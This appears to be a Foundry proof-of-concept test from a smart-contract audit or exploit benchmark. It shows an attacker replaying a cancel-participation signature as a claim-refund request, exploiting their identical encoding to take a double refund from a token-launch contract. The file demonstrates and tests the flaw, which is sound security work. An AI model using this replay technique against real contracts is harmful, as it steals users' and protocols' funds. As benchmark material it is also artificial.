// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_254_L06_r1 is ExhibitHarness {
    function _participate() internal {
        ParticipationRequest memory request = _createParticipationRequest();
        bytes memory signature = _signRequest(abi.encode(request));
        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(request.launchGroupId, request.currency, request.tokenAmount));
        launch.participate(request, signature);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // relies on operator batchRefund / manager completing group

        _setupLaunchGroup();
        _participate();

        // Cancel request signed by the authorized signer (never executed)
        CancelParticipationRequest memory cancelReq = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 days
        });
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));

        // Manager completes the group; operator batch-refunds the participation
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        vm.prank(operator);
        launch.batchRefund(testLaunchGroupId, ids);

        uint256 balBefore = currency.balanceOf(user1);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        // Attacker replays the cancel signature as a ClaimRefundRequest (identical encoding)
        ClaimRefundRequest memory claimReq = ClaimRefundRequest({
            chainId: cancelReq.chainId,
            launchId: cancelReq.launchId,
            launchGroupId: cancelReq.launchGroupId,
            launchParticipationId: cancelReq.launchParticipationId,
            userId: cancelReq.userId,
            userAddress: cancelReq.userAddress,
            requestExpiresAt: cancelReq.requestExpiresAt
        });
        vm.prank(user1);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.claimRefund.selector, claimReq, cancelSig)
        );
        assertTrue(ok, "replay call failed");

        uint256 balAfter = currency.balanceOf(user1);
        assertGt(balAfter, balBefore, "no double refund gained");
    }
}
